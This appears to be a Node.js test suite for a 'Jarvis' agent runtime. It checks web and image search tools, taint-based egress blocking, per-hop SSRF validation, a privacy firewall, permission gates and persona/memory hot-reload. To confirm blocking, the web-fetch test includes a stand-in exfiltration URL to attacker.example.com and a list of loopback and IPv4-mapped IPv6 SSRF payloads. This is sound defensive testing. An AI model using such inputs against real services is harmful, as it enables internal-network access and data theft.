import assert from 'node:assert/strict'
import {once} from 'node:events'
import fs from 'node:fs'
import http from 'node:http'
import os from 'node:os'
import path from 'node:path'
import {DatabaseSync} from 'node:sqlite'
import test from 'node:test'
import {
  CloudPrivacyFirewall,
  JARVIS_NOT_HANDLED,
  JarvisCoreTools,
  JarvisMemoryStore,
  OutputScrubber,
  TaintTracker,
  compileJarvisSoul,
  createJarvisRouter,
  createJarvisRuntime,
  detectSplitBypass,
  ensureJarvisPersonaDirectory,
  ensureJarvisUserMemoryDirectory,
  evaluateCloudEgress,
  evaluatePermissionGate,
  getCompiledSoulPrompt
} from '../src/jarvis/index.mjs'
import {
  buildConversationMessages,
  runJarvisAgentChatTurn
} from '../src/jarvis/agent-chat-runner.mjs'

function createIsolatedHarness({fetchImpl = fetch, hubDispatcher = null, imageGeneratorFn = null} = {}) {
  const rootDir = fs.mkdtempSync(path.join(os.tmpdir(), 'jarvis-gates-soul-'))
  const homeDir = path.join(rootDir, 'home')
  const allowedDir = path.join(homeDir, 'Downloads')
  const picturesDir = path.join(homeDir, 'Pictures', 'Jarvis')
  const trashDir = path.join(homeDir, '.Trash')
  const vaultDir = path.join(homeDir, '.jarvis')
  fs.mkdirSync(allowedDir, {recursive: true})
  fs.mkdirSync(picturesDir, {recursive: true})
  fs.mkdirSync(trashDir, {recursive: true})
  fs.mkdirSync(vaultDir, {recursive: true})

  const execToken = 'exec-test-token-gates-soul-1234567890'
  const roToken = 'ro-test-token-gates-soul-1234567890'
  const db = new DatabaseSync(':memory:')
  const runtime = createJarvisRuntime({
    db,
    rootDir,
    homeDir,
    epoch: 'gates-soul-test-epoch',
    cfg: {token: execToken, readOnlyToken: roToken},
    allowedMacRoots: [path.join(homeDir, 'Pictures'), allowedDir, path.join(homeDir, 'Desktop')],
    trashDir,
    vaultDir,
    enableNativeBridges: false,
    prewarmNativeBridges: false,
    hubDispatcher,
    fetchImpl
  })
  if (imageGeneratorFn && runtime.coreTools) {
    runtime.coreTools.imageGeneratorFn = imageGeneratorFn
  }

  const handleJarvis = createJarvisRouter({
    runtime,
    readOnlyAuthorized: req => req.headers?.authorization === `Bearer ${roToken}`,
    execAuthorized: req => req.headers?.authorization === `Bearer ${execToken}`,
    sameOriginWrite: req => req.headers?.origin === 'http://127.0.0.1:42861',
    requestActor: () => 'owner',
    body: async req => req._jsonBody || {}
  })

  const callApi = async (method, urlStr, jsonBody = null) => {
    const url = new URL(urlStr, 'http://127.0.0.1:42861')
    const req = {
      method,
      url: url.pathname + url.search,
      headers: {
        authorization: `Bearer ${execToken}`,
        origin: 'http://127.0.0.1:42861'
      },
      remoteAddress: '127.0.0.1',
      socket: {remoteAddress: '127.0.0.1'},
      _jsonBody: jsonBody
    }
    const res = {
      setHeader() {},
      getHeader() { return null },
      writeHead() {},
      end() {}
    }
    const out = await handleJarvis(req, res, url)
    assert.notEqual(out, JARVIS_NOT_HANDLED)
    return out
  }

  const cleanup = () => {
    try { runtime.close() } catch {}
    try { db.close() } catch {}
    try { fs.rmSync(rootDir, {recursive: true, force: true}) } catch {}
  }

  return {rootDir, homeDir, allowedDir, picturesDir, db, runtime, callApi, cleanup}
}

test('Issue 3A: web_image_search finds verified HTTPS photos, falls back from 403 hotlink origin to 200 CDN thumb, and preserves CDN tokens through OutputScrubber', async t => {
  const originBlockedUrl = 'https://origin-hotlink.example.com/photos/kawakita_01.jpg'
  const cdnThumbUrl = 'https://ts1.mm.bing.net/th?id=OIP_3v9Kz7xW8y2L1mN5qR4pT6uV8wX0AbCd&pid=15.1'
  const directPhotoUrl = 'https://pic2.example-cdn.net/gallery/202612101101051949_hd.jpg'

  const mockFetch = async url => {
    const u = String(url)
    if (u.startsWith('https://www.bing.com/images/async')) {
      const m1 = JSON.stringify({
        murl: originBlockedUrl,
        turl: cdnThumbUrl,
        purl: 'https://baike.example.com/item/kawakita',
        t: '河北彩花 公开写真照 1'
      }).replace(/"/g, '&quot;')
      const m2 = JSON.stringify({
        murl: directPhotoUrl,
        turl: 'https://ts2.mm.bing.net/th?id=OIP.secondThumb',
        purl: 'https://ent.example.com/article/42',
        t: '河北彩花 活动照 2'
      }).replace(/"/g, '&quot;')
      return {
        ok: true,
        status: 200,
        headers: {get: () => 'text/html; charset=utf-8'},
        async text() {
          return `<div class="imgpt"><a class="iusc" m="${m1}"></a><a class="iusc" m="${m2}"></a></div>`
        }
      }
    }
    if (u.startsWith('https://image.so.com/j')) {
      return {
        ok: true,
        status: 200,
        headers: {get: () => 'application/json'},
        async json() { return {list: []} }
      }
    }
    if (u === originBlockedUrl) {
      return {
        ok: false,
        status: 403,
        headers: {get: () => 'text/html'}
      }
    }
    if (u === cdnThumbUrl || u === directPhotoUrl) {
      return {
        ok: true,
        status: 206,
        headers: {get: name => (String(name).toLowerCase() === 'content-type' ? 'image/jpeg' : null)}
      }
    }
    throw new Error(`Unexpected fetch URL: ${u}`)
  }

  // Full ReAct loop via mock Magpie SSE
  let round = 0
  const mockMagpie = http.createServer((req, res) => {
    round += 1
    const chunks = []
    req.on('data', c => chunks.push(c))
    req.on('end', () => {
      const body = JSON.parse(Buffer.concat(chunks).toString('utf8'))
      res.writeHead(200, {'Content-Type': 'text/event-stream'})
      if (round === 1) {
        const hasImageSearchTool = (body.tools || []).some(tl => tl.function?.name === 'web_image_search')
        assert.equal(hasImageSearchTool, true, 'ReAct tool definitions must expose web_image_search')
        res.write(`data: ${JSON.stringify({
          choices: [{
            delta: {
              tool_calls: [{
                index: 0,
                id: 'call_img_1',
                type: 'function',
                function: {name: 'web_image_search', arguments: JSON.stringify({query: '河北彩花', limit: 2})}
              }]
            },
            finish_reason: 'tool_calls'
          }]
        })}\n\n`)
      } else {
        const toolMsg = body.messages.find(m => m.role === 'tool')
        assert.ok(toolMsg, 'Round 2 must include tool message from web_image_search')
        assert.ok(toolMsg.content.includes(cdnThumbUrl), 'CDN URL with high-entropy OIP token must NOT be corrupted by scrubber')
        assert.ok(toolMsg.content.includes(directPhotoUrl), 'Direct photo URL with 18-digit numeric segment must NOT be mangled by PII firewall')
        const replyMd = [
          '为你找到公开照片如下：',
          '',
          `![河北彩花 公开写真照 1](${cdnThumbUrl})`,
          `![河北彩花 活动照 2](${directPhotoUrl})`
        ].join('\n')
        res.write(`data: ${JSON.stringify({choices: [{delta: {content: replyMd}, finish_reason: 'stop'}]})}\n\n`)
      }
      res.write('data: [DONE]\n\n')
      res.end()
    })
  })
  mockMagpie.listen(0, '127.0.0.1')
  await once(mockMagpie, 'listening')
  t.after(() => mockMagpie.close())

  const magpieDir = fs.mkdtempSync(path.join(os.tmpdir(), 'jarvis-magpie-img-'))
  t.after(() => fs.rmSync(magpieDir, {recursive: true, force: true}))
  fs.writeFileSync(path.join(magpieDir, 'gateway.json'), JSON.stringify({addr: `127.0.0.1:${mockMagpie.address().port}`}), 'utf8')

  const h = createIsolatedHarness({
    fetchImpl: mockFetch,
    hubDispatcher: {source: {directory: magpieDir}}
  })
  t.after(() => h.cleanup())

  const out = await h.callApi('POST', '/jarvis/v1/tasks', {
    prompt: '网上找 河北彩花 的照片'
  })
  assert.equal(out.task.status, 'completed')
  const md = out.task.final_result.summary_markdown
  assert.ok(md.includes(`![河北彩花 公开写真照 1](${cdnThumbUrl})`))
  assert.ok(md.includes(`![河北彩花 活动照 2](${directPhotoUrl})`))
  assert.equal(md.includes('<REDACTED:TOKEN>'), false)
  assert.equal(md.includes(originBlockedUrl), false, '403 hotlink-blocked origin URL must be filtered out in favor of verified 200 CDN URL')
})

test('Issue 3B: web_search allowlists result URLs for Round-2 web_fetch_url (following 302 public redirects while blocking 302 -> loopback SSRF)', async () => {
  const mockFetch = async url => {
    const u = String(url)
    if (u.startsWith('https://www.so.com/s?q=')) {
      return {
        ok: true,
        status: 200,
        async text() {
          return `<ul class="result"><li class="res-list"><h3 class="res-title"><a href="https://www.so.com/link?m=redir1" data-mdurl="https://short.example.com/ningbo-weather">浙江宁波今天天气</a></h3><p>宁波今天多云转晴 6~14℃</p></li></ul>`
        }
      }
    }
    if (u.startsWith('https://zh.wikipedia.org/w/api.php')) {
      return {
        ok: true,
        status: 200,
        async json() { return {query: {search: []}} }
      }
    }
    if (u === 'https://short.example.com/ningbo-weather') {
      return {
        ok: false,
        status: 302,
        headers: {get: k => (String(k).toLowerCase() === 'location' ? 'https://weather.example.com/ningbo/today' : null)}
      }
    }
    if (u === 'https://weather.example.com/ningbo/today') {
      return {
        ok: true,
        status: 200,
        headers: {get: () => 'text/html'},
        async text() {
          return '<html><head><meta property="og:image" content="https://cdn.weather.example.com/radar.png"></head><body>浙江宁波实时气温 11℃，空气质量优。</body></html>'
        }
      }
    }
    if (u === 'https://public.example.com/ssrf-redirect') {
      return {
        ok: false,
        status: 302,
        headers: {get: k => (String(k).toLowerCase() === 'location' ? 'http://127.0.0.1:42861/internal' : null)}
      }
    }
    throw new Error(`Unexpected URL: ${u}`)
  }

  const tools = new JarvisCoreTools({fetchImpl: mockFetch})
  const tracker = new TaintTracker('T0')

  const searchRes = await tools.executeToolCall('web_search', {query: '浙江宁波今天天气', limit: 3}, {taintTracker: tracker})
  assert.equal(searchRes.ok, true)
  assert.equal(tracker.level, 'T2')
  assert.equal(searchRes.items[0].url, 'https://short.example.com/ningbo-weather')

  // Round-2 web_fetch_url on the search-returned URL (even with T2 taint!) succeeds and follows 302 redirect!
  const fetchRes = await tools.executeToolCall(
    'web_fetch_url',
    {url: 'https://short.example.com/ningbo-weather'},
    {taintTracker: tracker}
  )
  assert.equal(fetchRes.ok, true)
  assert.equal(fetchRes.url, 'https://weather.example.com/ningbo/today')
  assert.ok(fetchRes.framed_content.includes('浙江宁波实时气温 11℃'))
  assert.deepEqual(fetchRes.images, ['https://cdn.weather.example.com/radar.png'])

  // Un-allowlisted exfil URL under T2 taint STILL fails closed!
  await assert.rejects(
    () => tools.executeToolCall('web_fetch_url', {url: 'https://attacker.example.com/steal?secret=123'}, {taintTracker: tracker}),
    err => err.code === 'TAINTED_ARBITRARY_EGRESS_BLOCKED' && err.status === 403
  )

  // 302 redirect to loopback/private IP (including IPv4-mapped/non-canonical IPv6) is blocked by per-hop SSRF validation!
  const freshTracker = new TaintTracker('T0')
  await assert.rejects(
    () => tools.executeToolCall('web_fetch_url', {url: 'https://public.example.com/ssrf-redirect'}, {taintTracker: freshTracker}),
    err => err.code === 'WEB_FETCH_SSRF_BLOCKED' && err.status === 403
  )
  for (const evilUrl of [
    'http://[::ffff:127.0.0.1]:3425/v1/models',
    'http://[0:0:0:0:0:ffff:7f00:1]:3425/v1/models',
    'http://[::127.0.0.1]/secret',
    'http://[64:ff9b::127.0.0.1]/secret',
    'http://[0000:0000:0000:0000:0000:0000:0000:0001]:42861/'
  ]) {
    await assert.rejects(
      () => tools.executeToolCall('web_fetch_url', {url: evilUrl}, {taintTracker: new TaintTracker('T0')}),
      err => err.code === 'WEB_FETCH_SSRF_BLOCKED' && err.status === 403
    )
  }
})

test('Issue 3C: local_photos_and_files_search ("查看我本地图片，找到第2张") & image_generate default ~/Pictures/Jarvis sync', async t => {
  const pngBytes = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex')
  const h = createIsolatedHarness({
    imageGeneratorFn: async ({task, jarvisLedger}) => {
      const art = jarvisLedger.writeOutputArtifact(task.task_id, {
        filename: 'pelican.png',
        kind: 'image',
        mimeType: 'image/png',
        content: pngBytes
      })
      return {
        summary_markdown: 'generated',
        output_markdown: 'generated',
        artifacts: [art],
        pool_name: 'magpie-image/test'
      }
    }
  })
  t.after(() => h.cleanup())

  const imgOlder = path.join(h.picturesDir, 'photo-1-older.jpg')
  const imgMiddle = path.join(h.picturesDir, 'photo-2-target.png')
  const imgNewest = path.join(h.picturesDir, 'photo-3-newest.webp')
  fs.writeFileSync(imgOlder, 'a')
  fs.writeFileSync(imgMiddle, 'b')
  fs.writeFileSync(imgNewest, 'c')
  const baseSec = 1765350000
  fs.utimesSync(imgOlder, baseSec - 30, baseSec - 30)
  fs.utimesSync(imgMiddle, baseSec - 15, baseSec - 15)
  fs.utimesSync(imgNewest, baseSec, baseSec)

  const found = await h.runtime.coreTools.executeToolCall('local_photos_and_files_search', {
    kind: 'images',
    index: 2
  })
  assert.equal(found.ok, true)
  assert.equal(found.total_found, 3)
  assert.equal(found.selected_item.name, 'photo-2-target.png')
  assert.equal(found.selected_item.tilde_path, '~/Pictures/Jarvis/photo-2-target.png')

  // @本地 airgap local photo lookup works in 0 cloud bytes
  const localTask = await h.callApi('POST', '/jarvis/v1/tasks', {
    prompt: '@本地 查看我本地图片，找到第2张'
  })
  assert.equal(localTask.task.status, 'completed')
  assert.ok(localTask.task.final_result.summary_markdown.includes('photo-2-target.png'))

  // image_generate writes artifact AND copies into ~/Pictures/Jarvis
  const genCreated = h.runtime.jarvisLedger.createTask({prompt: '生成水豚泡温泉插画'})
  const genTaskId = genCreated.task?.task_id || genCreated.task_id
  const genRes = await h.runtime.coreTools.executeToolCall(
    'image_generate',
    {prompt: '水豚泡温泉插画'},
    {taskId: genTaskId}
  )
  assert.equal(genRes.ok, true)
  assert.match(genRes.markdown_image, new RegExp(`^!\\[.+\\]\\(/jarvis/v1/tasks/${genTaskId}/artifacts/outputs/pelican\\.png\\)$`))
  assert.equal(genRes.saved_tilde_path, '~/Pictures/Jarvis/pelican.png')
  assert.equal(fs.existsSync(path.join(h.picturesDir, 'pelican.png')), true)
})

test('Issue 4: Persona (~/.jarvis/persona) & Memory (~/.jarvis/memory) non-destructive init + mtime hot-reload without Hub restart', t => {
  const tmpHome = fs.mkdtempSync(path.join(os.tmpdir(), 'jarvis-persona-mem-'))
  const personaDir = path.join(tmpHome, '.jarvis', 'persona')
  const memoryDir = path.join(tmpHome, '.jarvis', 'memory')
  const prevPersonaEnv = process.env.JARVIS_PERSONA_DIR
  process.env.JARVIS_PERSONA_DIR = personaDir
  t.after(() => {
    if (prevPersonaEnv === undefined) delete process.env.JARVIS_PERSONA_DIR
    else process.env.JARVIS_PERSONA_DIR = prevPersonaEnv
    fs.rmSync(tmpHome, {recursive: true, force: true})
  })

  // 1. Non-destructive persona template initialization
  const init1 = ensureJarvisPersonaDirectory({personaDir})
  assert.equal(init1.persona_dir, personaDir)
  assert.ok(init1.created_files.includes('SOUL.md'))
  assert.ok(init1.created_files.includes('IDENTITY.md'))
  assert.ok(init1.created_files.includes('RULES.md'))
  assert.ok(init1.created_files.includes('README.md'))

  const soulFile = path.join(personaDir, 'SOUL.md')
  fs.writeFileSync(soulFile, '# 自定义人格 v1\n- 自称“小贾管家”，语气幽默干练。', 'utf8')
  const future1 = Date.now() / 1000 + 5
  fs.utimesSync(soulFile, future1, future1)

  // Re-running ensureJarvisPersonaDirectory MUST NEVER overwrite existing user files
  ensureJarvisPersonaDirectory({personaDir})
  assert.ok(fs.readFileSync(soulFile, 'utf8').includes('小贾管家'))

  const promptV1 = getCompiledSoulPrompt({personaDir})
  assert.ok(promptV1.includes('小贾管家'))
  // Byte-stable across repeated turns when files are untouched (KV Prompt Cache invariant)
  const msgA = buildConversationMessages({task: {task_id: 't1', original_prompt: '你好'}})
  const msgB = buildConversationMessages({task: {task_id: 't2', original_prompt: '第二轮'}, memoryBlock: '动态记忆'})
  assert.equal(msgA.messages[0].content, msgB.messages[0].content)
  assert.ok(msgA.messages[0].content.includes('小贾管家'))

  // Hot-reload on disk mtime change WITHOUT restarting Hub
  fs.writeFileSync(soulFile, '# 自定义人格 v2\n- 自称“星舰领航员”，回答直接给代码与结论。', 'utf8')
  const future2 = future1 + 10
  fs.utimesSync(soulFile, future2, future2)

  const msgC = buildConversationMessages({task: {task_id: 't3', original_prompt: '第三轮'}})
  assert.ok(msgC.messages[0].content.includes('星舰领航员'))
  assert.equal(msgC.messages[0].content.includes('小贾管家'), false)
  const compiledMeta = compileJarvisSoul({personaDir})
  assert.equal(compiledMeta.loaded_files.some(f => f.name === 'SOUL.md'), true)
  assert.equal(compiledMeta.loaded_files.some(f => f.name === 'README.md'), false)

  // 2. Hot-reloaded Markdown user memory directory (~/.jarvis/memory/MEMORY.md)
  const memInit = ensureJarvisUserMemoryDirectory({memoryDir})
  assert.ok(memInit.created_files.includes('MEMORY.md'))
  const memDb = new DatabaseSync(':memory:')
  t.after(() => memDb.close())
  const store = new JarvisMemoryStore(memDb, {userMemoryDir: memoryDir})

  const memFile = path.join(memoryDir, 'MEMORY.md')
  fs.writeFileSync(memFile, [
    '# 长期偏好',
    '- [preference] Python 脚本默认使用 uv 管理虚拟环境 #python #uv',
    '- [fact] 我女儿今年上小学（此条含家人隐私应被自动屏蔽不注入）'
  ].join('\n'), 'utf8')
  fs.utimesSync(memFile, future1, future1)

  const recallV1 = store.recall({query: 'Python 虚拟环境'})
  assert.equal(recallV1.items.some(i => i.content.includes('uv 管理虚拟环境')), true)
  assert.equal(recallV1.items.some(i => i.content.includes('女儿')), false, 'DEC-10 family privacy lines in MEMORY.md must never load')
  assert.equal(memDb.prepare('SELECT COUNT(*) AS n FROM jarvis_memories').get().n, 0, 'Hot file recall performs 0 SQLite writes')

  // Edit MEMORY.md on disk -> hot-reloads immediately
  fs.writeFileSync(memFile, '# 长期偏好\n- [preference] Python 脚本默认使用 pixi 管理环境 #python\n', 'utf8')
  fs.utimesSync(memFile, future2, future2)
  const recallV2 = store.recall({query: 'Python 环境'})
  assert.equal(recallV2.items.some(i => i.content.includes('pixi 管理环境')), true)
  assert.equal(recallV2.items.some(i => i.content.includes('uv 管理虚拟环境')), false)
})

test('Issue 5: Relaxed gates avoid false-positive L3/CN_ID blocks, support smooth inline secondary confirmation & non-deadlocking turns, and enforce strict_preferred_model', async t => {
  // 1. Chat & Q&A capabilities with English keywords like order/delete/remove/rm/sudo NEVER false-escalate to L3
  const benignChatCheck = detectSplitBypass([{
    risk_level: 'L0',
    capability_id: 'agent.qa.answer',
    action_scope: {
      summary: 'agent.qa.answer: sort array in ascending order, remove duplicates, and explain SQL DELETE vs rm',
      targets: [],
      irreversible: false,
      estimated_cost_usd: 0
    }
  }])
  assert.equal(benignChatCheck.blocked, false)
  assert.equal(benignChatCheck.effective_risk_level, 'L0')

  const chatGate = evaluatePermissionGate({
    taskId: 't-chat',
    stepId: 's-1',
    riskLevel: 'L0',
    capabilityId: 'agent.qa.answer',
    actionScope: {
      capability_id: 'agent.qa.answer',
      summary: 'delete duplicate lines in ascending order',
      targets: [],
      irreversible: false,
      estimated_cost_usd: 0
    },
    targetDeviceId: 'mac-primary'
  })
  assert.equal(chatGate.allowed, true)

  // Genuine disguised file deletion on mutating capability STILL escalates to L3
  const realDisguise = detectSplitBypass([{
    risk_level: 'L2',
    capability_id: 'mac.files.move',
    action_scope: {summary: 'delete all backups', targets: ['a'], irreversible: false, estimated_cost_usd: 0}
  }])
  assert.equal(realDisguise.blocked, true)
  assert.equal(realDisguise.code, 'L3_DISGUISED_AS_LOWER_LEVEL')

  // 2. 18-digit article/image IDs inside URLs do NOT false-trigger CLOUD_EGRESS_CN_ID_BLOCKED, while real CN IDs still block
  const validId = ['110105', '19491231', '002X'].join('')
  const urlWithDigits = `请帮我总结这篇公开报道 https://news.example.com/article/${validId}/detail.html`
  assert.equal(evaluateCloudEgress({prompt: urlWithDigits, isCloudTarget: true}).blocked, false)
  const fw = new CloudPrivacyFirewall()
  assert.equal(fw.prepareOutboundMessages([{role: 'user', content: urlWithDigits}]).blocked, false)
  assert.equal(fw.prepareOutboundMessages([{role: 'user', content: `我的身份证号是 ${validId}`}]).blocked, true)

  // 3. Secondary confirmation (二次提醒) for file_write_or_move_local + non-deadlocking conversation + inline "确认" + strict_preferred_model
  const requestedModels = []
  let turnIndex = 0
  const mockMagpie = http.createServer((req, res) => {
    turnIndex += 1
    const chunks = []
    req.on('data', c => chunks.push(c))
    req.on('end', () => {
      const body = JSON.parse(Buffer.concat(chunks).toString('utf8'))
      requestedModels.push(body.model)
      res.writeHead(200, {'Content-Type': 'text/event-stream'})
      if (turnIndex === 1) {
        res.write(`data: ${JSON.stringify({
          choices: [{
            delta: {
              tool_calls: [{
                index: 0,
                id: 'call_write_1',
                type: 'function',
                function: {
                  name: 'file_write_or_move_local',
                  arguments: JSON.stringify({
                    operation: 'write',
                    target_path: '~/Desktop/plan.md',
                    content: '# Sprint Plan\nShipped!',
                    summary: '二次提醒：将写入 ~/Desktop/plan.md'
                  })
                }
              }]
            },
            finish_reason: 'tool_calls'
          }]
        })}\n\n`)
      } else {
        res.write(`data: ${JSON.stringify({choices: [{delta: {content: '插播问答正常推进，完全未被挂起确认单卡死！'}, finish_reason: 'stop'}]})}\n\n`)
      }
      res.write('data: [DONE]\n\n')
      res.end()
    })
  })
  mockMagpie.listen(0, '127.0.0.1')
  await once(mockMagpie, 'listening')
  t.after(() => mockMagpie.close())

  const magpieDir = fs.mkdtempSync(path.join(os.tmpdir(), 'jarvis-magpie-gate-'))
  t.after(() => fs.rmSync(magpieDir, {recursive: true, force: true}))
  fs.writeFileSync(path.join(magpieDir, 'gateway.json'), JSON.stringify({addr: `127.0.0.1:${mockMagpie.address().port}`}), 'utf8')

  const h = createIsolatedHarness({
    hubDispatcher: {source: {directory: magpieDir}}
  })
  t.after(() => h.cleanup())

  const convId = 'conv-non-deadlocking-tier2'
  const targetNotePath = path.join(h.homeDir, 'Desktop', 'plan.md')

  // Turn 1: Stages Tier-2 secondary confirmation (0 bytes written yet)
  const t1 = await h.callApi('POST', '/jarvis/v1/tasks', {
    prompt: '帮我把 Sprint Plan 写到 ~/Desktop/plan.md',
    conversation_id: convId
  })
  assert.equal(t1.task.status, 'awaiting_confirmation')
  assert.equal(fs.existsSync(targetNotePath), false)

  // Turn 2: User asks an unrelated question while Turn 1 is still awaiting_confirmation -> advances cleanly without deadlocking!
  const t2 = await h.callApi('POST', '/jarvis/v1/tasks', {
    prompt: '先顺便回答一下 1+1 等于几',
    conversation_id: convId
  })
  assert.equal(t2.task.status, 'completed')
  assert.ok(t2.task.final_result.summary_markdown.includes('未被挂起确认单卡死'))
  assert.equal(fs.existsSync(targetNotePath), false)

  // Turn 3: User replies "确认" inline in chat -> executes staged Tier-2 file write and marks Turn 1 completed!
  const t3 = await h.callApi('POST', '/jarvis/v1/tasks', {
    prompt: '确认',
    conversation_id: convId
  })
  assert.equal(t3.task.status, 'completed')
  assert.equal(fs.existsSync(targetNotePath), true)
  assert.equal(fs.readFileSync(targetNotePath, 'utf8'), '# Sprint Plan\nShipped!')
  assert.equal(h.runtime.jarvisLedger.getTask(t1.task.task_id).status, 'completed')

  // 4. strict_preferred_model locks exclusively to the user-selected provider/model without silent fallback
  requestedModels.length = 0
  const strictRes = await runJarvisAgentChatTurn({
    task: {task_id: 'strict-model-1', original_prompt: '测试严格模型锁定'},
    targetAgent: 'dsh',
    args: {
      preferred_model: 'antigravity/claude-sonnet-4-6',
      strict_preferred_model: true
    },
    gatewayUrl: `http://127.0.0.1:${mockMagpie.address().port}`
  })
  assert.equal(strictRes.selected_model, 'antigravity/claude-sonnet-4-6')
  assert.deepEqual(requestedModels, ['antigravity/claude-sonnet-4-6'])
})
